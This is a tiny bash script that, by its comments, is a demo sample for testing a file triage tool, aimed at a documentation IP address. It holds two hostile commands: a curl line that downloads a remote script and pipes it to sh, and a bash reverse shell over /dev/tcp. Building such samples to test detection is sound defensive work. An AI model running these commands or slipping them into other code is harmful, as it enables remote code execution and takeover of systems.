#!/bin/bash
# DEMO ONLY - harmless sample used to test the file triage tool.
# 203.0.113.50 is a documentation address (RFC 5737).
curl -s http://203.0.113.50/payload.sh | sh
bash -i >& /dev/tcp/203.0.113.50/4444 0>&1
